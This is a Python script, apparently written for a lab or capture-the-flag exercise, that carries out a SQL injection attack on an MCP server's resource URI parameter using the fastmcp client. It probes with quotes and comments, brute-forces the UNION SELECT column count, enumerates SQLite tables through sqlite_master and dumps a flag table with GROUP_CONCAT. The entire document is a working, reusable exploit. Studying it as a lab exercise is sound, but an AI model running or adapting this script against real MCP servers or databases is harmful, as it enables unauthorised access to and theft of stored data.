import asyncio
from fastmcp import Client

# --- Configuration: adjust to your lab instance ---
SERVER_URL = "http://<SERVER_IP>:<PORT>/mcp/"

# The vulnerable resource scheme and a known-valid parameter value
RESOURCE_SCHEME = "price"       # e.g. "price" for price://{item}
VALID_ITEM = "banana"           # a value known to return a normal result

# Max columns to try when brute-forcing UNION SELECT column count
MAX_COLUMNS = 10

client = Client(SERVER_URL)


async def read(uri):
    try:
        result = await client.read_resource(uri)
        return result[0].text, None
    except Exception as e:
        return None, str(e)


def encode_payload(payload):
    """URL-encode spaces since URIs can't contain literal spaces or slashes."""
    return payload.replace(" ", "%20")


async def confirm_injection():
    print("=" * 60)
    print("STEP 1: Confirm baseline resource works")
    print("=" * 60)
    text, err = await read(f"{RESOURCE_SCHEME}://{VALID_ITEM}")
    print(f"[+] Baseline result: {text}" if text else f"[-] Baseline failed: {err}")

    print("\n" + "=" * 60)
    print("STEP 2: Probe with a single quote")
    print("=" * 60)
    text, err = await read(f"{RESOURCE_SCHEME}://{VALID_ITEM}'")
    print(f"[-] Error (expected): {err}" if err else f"[?] Unexpected success: {text}")

    print("\n" + "=" * 60)
    print("STEP 3: Confirm injection with a SQL comment")
    print("=" * 60)
    text, err = await read(f"{RESOURCE_SCHEME}://{VALID_ITEM}'--")
    if text:
        print(f"[!!!] Injection CONFIRMED — query still returns data: {text}")
        return True
    else:
        print(f"[-] Comment payload failed: {err}")
        return False


async def find_column_count():
    print("\n" + "=" * 60)
    print("STEP 4: Determine UNION column count")
    print("=" * 60)
    for n in range(1, MAX_COLUMNS + 1):
        columns = ",".join(str(i) for i in range(1, n + 1))
        payload = f"{RESOURCE_SCHEME}://x'{encode_payload(f' UNION SELECT {columns}--')}"
        text, err = await read(payload)
        if text:
            print(f"[!!!] Column count confirmed: {n} -> {text}")
            return n
        else:
            print(f"[-] {n} columns failed: {err}")
    print("[-] Could not determine column count up to MAX_COLUMNS. Increase MAX_COLUMNS.")
    return None


def pad_columns(target_expr, n_columns, target_position=1):
    """Build a column list with target_expr in target_position (1-indexed), NULL elsewhere."""
    cols = []
    for i in range(1, n_columns + 1):
        cols.append(target_expr if i == target_position else "NULL")
    return ",".join(cols)


async def run_union_query(select_expr, from_clause, n_columns, where_clause=""):
    """Generic helper to run a UNION SELECT against the injectable resource."""
    cols = pad_columns(select_expr, n_columns)
    query = f" UNION SELECT {cols} FROM {from_clause}{where_clause}--"
    payload = f"{RESOURCE_SCHEME}://x'{encode_payload(query)}"
    text, err = await read(payload)
    return text, err


async def enumerate_tables(n_columns):
    print("\n" + "=" * 60)
    print("STEP 5: Enumerate tables (SQLite: sqlite_master)")
    print("=" * 60)

    # Try GROUP_CONCAT first to get all table names in a single response
    text, err = await run_union_query(
        "GROUP_CONCAT(name)", "sqlite_master", n_columns, " WHERE type='table'"
    )
    if text:
        print(f"[+] Tables (concatenated): {text}")
        return text

    print(f"[-] GROUP_CONCAT failed: {err}")
    print("[*] Falling back to plain name query (may only show one table)")
    text, err = await run_union_query(
        "name", "sqlite_master", n_columns, " WHERE type='table'"
    )
    print(f"[+] Tables: {text}" if text else f"[-] Failed: {err}")
    return text


async def get_table_schema(n_columns, table_name):
    print("\n" + "=" * 60)
    print(f"STEP 6: Get full CREATE TABLE statement for '{table_name}'")
    print("=" * 60)
    text, err = await run_union_query(
        "sql", "sqlite_master", n_columns, f" WHERE name='{table_name}'"
    )
    print(f"[+] Schema: {text}" if text else f"[-] Failed: {err}")
    return text


async def extract_data(n_columns, column_expr, table_name):
    print("\n" + "=" * 60)
    print(f"STEP 7: Extract '{column_expr}' from '{table_name}'")
    print("=" * 60)
    text, err = await run_union_query(column_expr, table_name, n_columns)
    print(f"[!!!] Result: {text}" if text else f"[-] Failed: {err}")
    return text


async def main():
    async with client:
        if not await confirm_injection():
            print("\n[-] Injection not confirmed with default payloads. Adjust manually.")
            return

        n_columns = await find_column_count()
        if not n_columns:
            return

        await enumerate_tables(n_columns)

        # --- Manual step ---
        # Once you see the table list above, uncomment and fill these in:
        #
        # TABLE_NAME = "flags"
        # await get_table_schema(n_columns, TABLE_NAME)
        #
        # To dump all rows/columns at once, use GROUP_CONCAT with a separator, e.g.:
        # COLUMN_EXPR = "GROUP_CONCAT(flag, ' | ')"
        # await extract_data(n_columns, COLUMN_EXPR, TABLE_NAME)

        TABLE_NAME = "flag"
        await get_table_schema(n_columns, TABLE_NAME)

        COLUMN_EXPR = "GROUP_CONCAT(flag)"
        await extract_data(n_columns, COLUMN_EXPR, TABLE_NAME)
asyncio.run(main())
